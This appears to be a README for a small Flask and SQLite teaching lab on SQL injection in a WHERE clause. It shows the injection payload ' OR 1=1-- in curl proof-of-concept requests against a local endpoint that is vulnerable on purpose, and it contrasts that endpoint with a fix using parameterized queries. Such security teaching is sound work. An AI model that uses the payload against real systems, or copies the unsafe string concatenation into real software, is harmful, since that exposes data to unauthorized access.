# SQL Injection in WHERE Clause (Flask + SQLite PoC)

A minimal Python/Flask lab demonstrating how unsafe string concatenation causes SQL Injection in a `WHERE` clause—and how Parameterized Queries fix it.

## 1. Why f-string Concatenation Breaks (`/vulnerable`)
When user input is directly inserted into an SQL query using Python f-strings, the database cannot tell the difference between SQL code and user data. Sending `' OR 1=1--` closes the string early, makes the `WHERE` condition always `TRUE`, and comments out `AND released = 1`—leaking hidden rows.

## 2. How Parameterized Queries Fix It (`/secure`)
Using a `?` placeholder and passing user input separately as a tuple `(category,)` keeps code and data strictly separated. SQLite treats the entire payload `' OR 1=1--` as a literal category name instead of executable SQL logic.

## 3. How to Run
```bash
git clone https://github.com/pratham324-wishhack/sqli-where-clause-poc.git
cd sqli-where-clause-poc
pip install -r requirements.txt
python app.py
'''

## 4. Proof of Concept (PoC)
normal request (/vulnerable):
curl -G --data-urlencode "category=GADGET" http://127.0.0.1:5000/vulnerable

output:
{"query":"SELECT name FROM products WHERE category = 'GADGET' AND released = 1","results":[["WATCH"]]}

SQLi Exploit (/vulnerable — leaks unreleased item):
curl -G --data-urlencode "category=GADGET' OR 1=1--" http://127.0.0.1:5000/vulnerable

output:
{"query":"SELECT name FROM products WHERE category = 'GADGET' OR 1=1--' AND released = 1","results":[["WATCH"],["SMART GLASSES"]]}

Patched Endpoint (/secure — attack blocked):
curl -G --data-urlencode "category=GADGET' OR 1=1--" http://127.0.0.1:5000/secure

output:
{"query":"SELECT name FROM products WHERE category = ? AND released = 1","results":[]}

## 5. Remediation
Always use Parameterized Queries (Prepared Statements) instead of string concatenation or f-strings when passing user input to SQL queries.
